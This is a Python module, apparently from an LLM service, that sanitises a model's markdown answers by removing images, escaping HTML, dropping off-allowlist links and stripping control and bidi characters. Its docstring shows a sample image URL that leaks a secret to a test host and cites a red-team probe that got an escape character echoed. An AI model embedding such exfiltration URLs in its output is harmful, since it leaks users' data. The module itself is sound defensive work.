"""Safe output (iteration 3, closes F7): the answer is checked before anyone sees it.

The model's answer is markdown, and markdown can make a browser fetch a URL by itself: an image
(![x](https://live.test/p.png?d=SECRET)) leaks whatever the model put in the URL the moment the
answer is shown. A link does the same when someone clicks it. So, before an answer leaves the graph:
- every image is removed, whatever its host: no image ever loads from an answer;
- raw HTML is shown as text, never rendered;
- a link is kept only if it is https and its host is one of the organisation's own (policy table
  link_hosts); anything else keeps its text and loses the URL, bare URLs included;
- reference-style definitions ([id]: url) that are not allowed are dropped;
- control characters are dropped (red team: garak's ansiescape probe got a raw ESC echoed back):
  C0 except tab and newline, DEL, C1, and the bidirectional overrides. An ANSI escape in an answer can
  recolour, hide or rewrite text in a terminal or log viewer, and a bidi override can make text read in a
  different order than it is stored. Letters nobody sees go too: whoever copies the answer would take them along.
Then a real markdown parser (markdown-it-py) reads the result. If it still finds an image, HTML or a
link to another host, the answer is sent as escaped plain text instead. It also looks for web addresses in the text
as it will be shown: the chat page makes a link of each, also right after a letter ("请访问https://...") and where
"&#104;" stands for the h (B-171). The model is never asked to behave; the output is made safe.
"""
from __future__ import annotations

import re
from urllib.parse import urlsplit

from markdown_it import MarkdownIt

from services import disguise

IMAGE_REMOVED = "[image removed]"
CONTROL_REMOVED = "control_characters"
LINK_REMOVED = "[link removed]"

_INLINE_IMAGE = re.compile(r"!\[(?P<alt>[^\]]*)\]\((?P<url>[^)]*)\)?")
_REF_IMAGE = re.compile(r"!\[(?P<alt>[^\]]*)\]\[(?P<ref>[^\]]*)\]")
_INLINE_LINK = re.compile(r"(?<!!)\[(?P<text>[^\]]*)\]\(\s*<?(?P<url>[^)\s>]*)>?(?:\s+(?:\"[^\"]*\"|'[^']*'))?\s*\)")
_REF_DEF = re.compile(r"^[ ]{0,3}\[(?P<ref>[^\]]+)\]:[ \t]*<?(?P<url>\S+?)>?(?:[ \t]+.*)?$", re.M)
_AUTOLINK = re.compile(r"<(?P<url>(?:https?|ftp|mailto|data|javascript):[^>\s]*)>", re.I)
_BARE_URL = re.compile(r"(?P<url>(?:https?://|ftp://|(?<![a-z0-9])www\.)[^\s<>()\[\]\"'`]+)", re.I)
# C0 controls except \t \n \r, DEL, C1 controls, bidi embeddings/overrides/isolates (U+202A-202E, U+2066-2069), and
# the letters nobody sees.
_CONTROL = re.compile(rf"[\x00-\x08\x0b\x0c\x0e-\x1f\x7f-\x9f\u202a-\u202e\u2066-\u2069{disguise.HIDDEN}]")
_ESCAPE = re.compile(r"([\\`*_{}\[\]()#+\-.!|<>~&])")

_md = MarkdownIt("commonmark", {"html": True}).enable("table").enable("strikethrough")


def _host(url: str) -> str:
    try:
        return (urlsplit(url if "://" in url else f"https://{url}").hostname or "").lower()
    except ValueError:
        return ""


# https, then a plain host name, then its end. A browser reads https://other.test\@ours.test as other.test and Python as
# ours.test, so an address with anything else in that place is not ours (B-311; policy/zta.rego has the same rule).
_PLAIN = re.compile(r"https://[a-z0-9.-]+(?::[0-9]+)?(?:[/?#]|$)", re.I)


def _allowed(url: str, hosts: list[str]) -> bool:
    url = url.strip()
    if not _PLAIN.match(url):
        return False
    host = _host(url)
    return bool(host) and any(host == h or host.endswith("." + h) for h in hosts)


def _unsafe_tokens(text: str, hosts: list[str]) -> list[str]:
    """What a real markdown parser still finds: images, HTML, links and addresses of other hosts."""
    problems = []

    def walk(tokens):
        in_link = 0
        for tok in tokens:
            in_link += {"link_open": 1, "link_close": -1}.get(tok.type, 0)
            if tok.type == "text" and not in_link:
                problems.extend("address" for m in _BARE_URL.finditer(tok.content)
                                if not _allowed(m.group("url"), hosts))
            if tok.type == "image":
                problems.append("image")
            elif tok.type in ("html_inline", "html_block"):
                problems.append("html")
            elif tok.type == "link_open" and not _allowed(tok.attrGet("href") or "", hosts):
                problems.append(f"link to {_host(tok.attrGet('href') or '') or 'unknown'}")
            if tok.children:
                walk(tok.children)

    walk(_md.parse(text))
    return problems


def plain_text(text: str) -> str:
    """Every markdown character escaped: shows exactly the characters, renders nothing."""
    return _ESCAPE.sub(r"\\\1", text)


def safe_markdown(text: str, hosts: list[str]) -> tuple[str, list[dict]]:
    """Returns the answer made safe, and what was removed ({"kind", "host"}) for traces. The host is
    kept out of the answer itself, so a leaking URL leaves no trace in what people see."""
    removed: list[dict] = []
    text, dropped = _CONTROL.subn("", text)
    if dropped:
        removed.append({"kind": CONTROL_REMOVED, "host": "", "count": dropped})
    defs = {m.group("ref").strip().lower(): m.group("url") for m in _REF_DEF.finditer(text)}

    def drop(kind: str, url: str, instead: str) -> str:
        removed.append({"kind": kind, "host": _host(url)})
        return instead

    def check(m: re.Match, instead: str) -> str:
        """The link as it stands when its host is allowed, else `instead`."""
        return m.group(0) if _allowed(m["url"], hosts) else drop("link", m["url"], instead)

    out = _INLINE_IMAGE.sub(lambda m: drop("image", m["url"], IMAGE_REMOVED), text)
    out = _REF_IMAGE.sub(lambda m: drop("image", defs.get(m["ref"].strip().lower(), ""), IMAGE_REMOVED), out)
    out = _AUTOLINK.sub(lambda m: check(m, LINK_REMOVED), out)
    out = _INLINE_LINK.sub(lambda m: check(m, f"{m['text']} {LINK_REMOVED}"), out)
    out = _REF_DEF.sub(lambda m: check(m, ""), out)
    # Bare URLs, outside the links kept above: protect kept links, rewrite the rest.
    kept: list[str] = []

    def keep(m):
        kept.append(m.group(0))
        return f"\x00{len(kept) - 1}\x00"

    out = _INLINE_LINK.sub(keep, out)
    out = _BARE_URL.sub(lambda m: check(m, LINK_REMOVED), out)
    out = re.sub(r"\x00(\d+)\x00", lambda m: kept[int(m.group(1))], out)
    out = out.replace("<", "&lt;")  # raw HTML shows as text
    if problems := _unsafe_tokens(out, hosts):
        removed.append({"kind": "fallback_plain_text", "host": ", ".join(sorted(set(problems)))})
        out = plain_text(_BARE_URL.sub(lambda m: m.group(0) if _allowed(m.group("url"), hosts) else LINK_REMOVED, text))
    return out, removed
